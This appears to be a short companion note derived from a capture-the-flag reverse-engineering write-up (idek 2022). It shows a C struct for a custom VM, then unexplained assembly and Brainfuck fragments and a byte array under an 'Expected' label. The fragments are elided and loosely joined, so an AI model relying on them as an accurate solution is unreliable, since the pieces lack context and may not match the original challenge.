Documented artifact:
struct instruct {
    uint16_t op, opr1, opr2;
};

struct vm {
        uint16_t reg[0x10000];
        uint16_t pc;
    struct {
        uint16_t LF: 1;  // SF ^ OF
        uint16_t ZF: 1;  // ZF
        uint16_t GF: 1;  // !(SF ^ OF | ZF)
        uint16_t FF: 1;  // set IF function fails
    } flags;
        void *ptrs[0x10000];
        struct instruct prog[0x10000];
        uint16_t mem[0x10000];
};

**Expected:** leave
retn
...
[-] ; clear `*p`
[->+>+[-]< ; copy `*p` to `*(p+2)`
...
[56,249,57,189,100,114,19,194,150,229,15,95,157,173,224,220,36,35,119,69,248,43,148,216,239,247,68,177,198,81,224,231,4,241,74,224,237,179,196,51,192,136,96,28,120,29,208,186,59,179]

## Source

- Repository: `r3kapig/writeup`
- Path: `20230119-idek2022-pwn_reverse/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20230119-idek2022-pwn_reverse/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
